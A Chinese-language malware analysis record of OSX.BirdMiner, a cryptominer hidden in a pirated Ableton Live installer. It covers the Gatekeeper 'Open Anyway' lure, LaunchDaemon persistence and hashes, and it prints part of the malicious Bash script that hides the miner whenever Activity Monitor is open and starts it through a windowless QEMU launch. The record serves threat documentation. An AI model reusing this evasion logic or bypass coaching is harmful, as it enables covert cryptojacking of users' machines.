# [sample] OSX.BirdMiner 盗版 Ableton 安装器绕过 Gatekeeper 与反活动监视器隐身挖矿样本（9f8dba1c）

* **攻击类型**：高危权限诱导 · macOS 盗版软件安装器诱导绕过 Gatekeeper（侧载放行）及反人工排查隐身挖矿
* **活跃时间与地区**：收录于 Malwarebytes 2019 年 6 月公开报告与 Objective-See 恶意样本档案库（归档编号 `OS-009`） · 面向 macOS 音频制作与盗版软件下载人群 · 原档案未披露具体受害地域与感染数量
* **涉事软件与样本**：
  * **伪装载体**：盗版 `Ableton Live` 音乐制作软件安装器（`BirdMiner.zip`）
  * **恶意家族**：`OSX.BirdMiner`
  * **持久化与组件路径**：`/Library/LaunchDaemons/com.unshavedly.plist`、`/usr/local/bin/arachnoidal`、`/usr/local/bin/essentia`，以及守护脚本 `tonsillith`（276 字节）与 `tormina`（240 字节）
  * **对抗手法**：随包图文指引手动绕过 Gatekeeper 点击 `Open Anyway`；运行期调用 `pgrep "Activity Monitor"` 探测系统监控并执行 `launchctl unload` 自卸载隐身；通过 QEMU HVF 硬件加速在后台无窗口运行挖矿负载
  * **样本哈希与本地总库**：
    * 本地解包核验主脚本 `tonsillith` SHA-256：`9f8dba1cea7c8a4d7701a6a3e2d826202ba7e00e30e9c836c734ad6842b8cb5e`（本地总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/OSX.BirdMiner_9f8dba1cea7c_BirdMiner.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/OSX.BirdMiner_9f8dba1cea7c8a4d.bin`）
    * 同包守护脚本 `tormina` SHA-256：`4179cdef4de0eef44039e9d03d42b3aeca06df533be74fc65f5235b21c9f0fb1`
    * 外层归档 `BirdMiner.zip` 历史档案标注 SHA-256：`8b66c31cc54ba92477bd59abb5a9ec2a2ec22afb8851b6a3aabe3d61849b6b76`；核心路径 `BirdMiner/arachnoidal` 历史档案标注 SHA-256：`904ad9bc506a09be0bb83079c07e9a93c99ba5d42ac89d444374d80efd7d8c11`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：盗版音乐制作软件安装器投递与伪装

* **行为序列与强迫交互**：
  1. 受害者从盗版软件站点或分享渠道下载伪装为 `Ableton Live` 破解安装包的归档文件（`BirdMiner.zip`）。
  2. 据 Malwarebytes 2019 年 6 月及 Objective-See 档案记录，外层安装器采用仿冒正版 Ableton 安装向导的窗口图标与标题以降低用户戒心（注：外层安装器 UI 与 DMG/PKG 未纳入本次本地脚本字节提取范围，系依据家族档案记录）。
* **真实诱骗原话 / 界面文案**：原文未披露具体安装包弹窗逐字原话（本地提取的 `tonsillith` 与 `tormina` 脚本自身无任何弹窗或密码提示字符串）。

#### 阶段 2：Gatekeeper 拦截与图文指引「仍要打开（Open Anyway）」绕过侧载

* **行为序列与强迫交互**：
  1. 由于盗版安装包未通过苹果开发者签名与公证，用户双击打开时默认触发 macOS Gatekeeper 安全拦截弹窗（提示 Apple 无法验证该应用不含恶意软件，仅提供 `Done` 与 `Move to Trash` 选项）。
  2. 为拆解系统侧载防线，投递方随安装包附带操作图文指引，手把手教导受害者通过「右键 → 打开」或进入「系统设置 → 隐私与安全性」找到被阻止提示并点击 `Open Anyway`（「仍要打开」）完成安装放行。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 依据 Objective-See 档案与 Malwarebytes 家族报告记录，投递方随包附带说明文档/图文教程，指导用户右键打开或前往系统安全设置点击「Open Anyway」（“仍要打开”）以放行未签名盗版安装器（外层教程原文未在本地二进制字节中直接提取）。

![阶段 2 实景（本机实拍 · 官方 Gatekeeper 拦截参照）：macOS Gatekeeper 默认阻断未验证应用的「Not Opened」告警弹窗（显示无法验证应用是否含恶意软件，提供 Done 与 Move to Trash 按钮）](../../assets/samples/macos/ref_official_apple_not_opened_alert.png)

![阶段 2 实景（本机实拍 · 官方隐私与安全性面板参照）：macOS「隐私与安全性（Privacy & Security）」设置面板，显示应用被阻止提示及用于手动绕过侧载拦截的「Open Anyway（仍要打开）」按钮](../../assets/samples/macos/ref_official_apple_privacy_security_pane.png)

#### 阶段 3：后台 LaunchDaemon 静默驻留与「活动监视器」反排查自卸载

* **行为序列与强迫交互**：
  1. 绕过 Gatekeeper 并完成安装后，安装器在系统中植入后台守护配置 `/Library/LaunchDaemons/com.unshavedly.plist`、`/usr/local/bin/arachnoidal`、`/usr/local/bin/essentia` 以及纯 Bash 守护脚本 `tonsillith` 与 `tormina`。
  2. 脚本运行全程不弹任何窗口、不索要密码。每次执行时，脚本首先调用 `pgrep "Activity Monitor"` 检测用户是否正打开 macOS「活动监视器」排查 CPU/内存异常占用：
     - 一旦检测到 `Activity Monitor` 正在运行（退出码为 `0`），立即执行 `launchctl unload -w /Library/LaunchDaemons/com.unshavedly.plist` 主动卸载自身后台服务（`tormina` 分支进一步执行 `sleep 900` 休眠 15 分钟），制造高负载进程「即时消失」的假象以躲避人工排查；
     - 当确认活动监视器未运行时，`tormina` 重新加载 `com.unshavedly.plist` 恢复驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为全后台静默脚本执行，零 UI 交互）。

#### 阶段 4：QEMU HVF 硬件加速隐蔽挖矿

* **行为序列与强迫交互**：
  1. 在 `pgrep "Activity Monitor"` 未命中排查进程的情况下，`tonsillith` 脚本直接启动 `/usr/local/bin/arachnoidal`，传入 `-m 3G -accel hvf,thread=multi -smp cpus=2 --cpu host /usr/local/bin/essentia -display none` 等 QEMU 虚拟化启动参数。
  2. 恶意软件借 macOS Hypervisor.framework（`hvf`）硬件加速以无显示窗口（`-display none`）模式分配 3 GB 内存与双核 CPU 资源运行隐藏挖矿环境，仅向外输出挖矿算力收益而无用户凭据窃密行为。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **本地磁盘实测脚本字节锚点**：
  * 主核验样本 `tonsillith`（276 字节 Bash 脚本，SHA-256 `9f8dba1cea7c8a4d7701a6a3e2d826202ba7e00e30e9c836c734ad6842b8cb5e`）明文包含：
    ```bash
    pgrep "Activity Monitor"
    if [ $? -eq 0 ]
    # 命中活动监视器时主动卸载自身 LaunchDaemon
    launchctl unload -w /Library/LaunchDaemons/com.unshavedly.plist
    # 未命中时以 QEMU HVF 硬件加速无窗口模式启动矿工环境
    /usr/local/bin/arachnoidal -m 3G -accel hvf,thread=multi -smp cpus=2 --cpu host /usr/local/bin/essentia -display none
    ```
  * 同包辅助脚本 `tormina`（240 字节 Bash 脚本，SHA-256 `4179cdef4de0eef44039e9d03d42b3aeca06df533be74fc65f5235b21c9f0fb1`）在命中 `Activity Monitor` 后执行 `unload` 并追加 `sleep 900` 延时避险，未命中时重新 `launchctl load` 加载 `/Library/LaunchDaemons/com.unshavedly.plist`。
* **静态边界说明**：
  * 本地深度字节提取直接证实了 `tonsillith` 与 `tormina` 两个 Bash 脚本的进程探测、`launchctl` 自我卸载与 QEMU 风格启动命令行；而外层盗版 Ableton 安装器 UI、Mach-O 二进制 `arachnoidal` 与 `.plist` 文件内部完整字节未包含在本次提取的脚本预览中，其安装引导与未签名侧载上下文系依据 Objective-See 档案（`OS-009`）及 Malwarebytes 2019 年 6 月报告关联记录。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 本案未附带独立外部抓取网页链接，分析依据 Objective-See 公开样本档案（`OS-009` / `BirdMiner.zip`）、Malwarebytes 2019 年 6 月公开分析档案及本地解压脚本字节取证整理。
* **真实下载样本**：
  * 本地核验主脚本 SHA-256：`9f8dba1cea7c8a4d7701a6a3e2d826202ba7e00e30e9c836c734ad6842b8cb5e`
  * 本地样本总库归档：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/OSX.BirdMiner_9f8dba1cea7c_BirdMiner.zip`
  * 本地样本总库载荷：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/OSX.BirdMiner_9f8dba1cea7c8a4d.bin`
